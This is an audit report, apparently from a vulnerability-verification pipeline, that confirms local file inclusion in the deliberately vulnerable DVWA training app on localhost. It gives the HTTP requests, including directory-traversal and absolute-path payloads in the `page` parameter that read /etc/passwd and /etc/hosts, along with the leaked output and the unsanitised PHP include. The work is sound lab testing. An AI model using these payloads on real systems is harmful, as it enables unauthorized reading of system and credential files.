# H6 Independent Audit — Local File Inclusion

**Hypothesis:** The file inclusion page at `vulnerabilities/fi/` uses the GET `page` parameter to include a file without validation, enabling local (or remote) file inclusion.

**Class:** file-inclusion  
**Location:** `vulnerabilities/fi/`  
**Auditor method:** independent reproduction (no verifier evidence consulted)  
**Target:** `http://localhost:4280` (DVWA, security level **low**)  
**Auth:** admin / password  
**Round:** 6  

## Success criterion (auditor-defined)

1. Intended in-app includes work via `?page=<local file>` (control).
2. Directory-traversal (or absolute path) via the same `page` parameter causes the server to include and return content of a system file that is **outside** the FI lesson directory.
3. Response body contains unambiguous host OS file contents (e.g. `/etc/passwd` entries such as `root:x:0:0:`), not merely an error message about a failed path.

## Step 1 — Authenticate and set security low

1. `GET /login.php` → extract `user_token`.
2. `POST /login.php` with `username=admin&password=password&Login=Login&user_token=...` → 302 to `index.php`, `PHPSESSID` set.
3. `POST /security.php` with `security=low&seclev_submit=Submit&user_token=...` → cookie `security=low`.

Session used for all subsequent requests: `Cookie: PHPSESSID=...; security=low`.

## Step 2 — Control: legitimate include

```http
GET /vulnerabilities/fi/?page=file1.php HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

**Response (200):** body included the intended lesson fragment:

```html
<div class="vulnerable_code_area">
<h3>File 1</h3>
...
Hello <em>admin</em><br />
Your IP address is: <em>...</em>
```

Same pattern for `page=file3.php` (File 3 content rendered). Confirms `page` is the include selector.

## Step 3 — LFI via path traversal (primary independent payload)

Auditor-chosen payload (directory walk out of the webroot include path):

```http
GET /vulnerabilities/fi/?page=../../../../../../etc/passwd HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

**Response headers:** `HTTP/1.1 200 OK`, `Content-Type: text/html;charset=utf-8`.

**Response body** contained full `/etc/passwd` content embedded in the page, including:

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
mysql:x:101:101:MySQL Server,,,:/nonexistent:/bin/false
```

These strings are characteristic of a Linux password file and are not present on a benign FI page. **LFI confirmed.**

## Step 4 — Absolute path variant (second independent payload)

```http
GET /vulnerabilities/fi/?page=/etc/passwd HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

**Response (200):** again contained `root:x:0:0:root:/root:/bin/bash` and other passwd lines. Shows no path normalization / allowlist at low security — raw user input is included.

## Step 5 — Second system file (`/etc/hosts`)

```http
GET /vulnerabilities/fi/?page=../../../../../../etc/hosts HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
```

**Response (200)** included:

```
127.0.0.1 localhost
::1 localhost ip6-localhost ip6-loopback
```

Confirms arbitrary readable local files, not a one-off quirk of `/etc/passwd`.

## Independent source corroboration (targets/dvwa, not verifier notes)

At security **low**, `vulnerabilities/fi/index.php` does:

```php
require_once ... "vulnerabilities/fi/source/{$vulnerabilityFile}"; // low.php
if( isset( $file ) )
	include( $file );
```

And `source/low.php` is only:

```php
$file = $_GET[ 'page' ];
```

No sanitization, allowlist, or path restriction between the GET parameter and `include()`. Live behavior matches this sink.

## Verdict

**audited-confirmed.** Independent live tests: authenticated session, security low; `page` parameter with `../../../../../../etc/passwd`, `/etc/passwd`, and `../../../../../../etc/hosts` all returned real OS file contents via `include`. Control includes (`file1.php`, `file3.php`) work as expected. Finding is real.
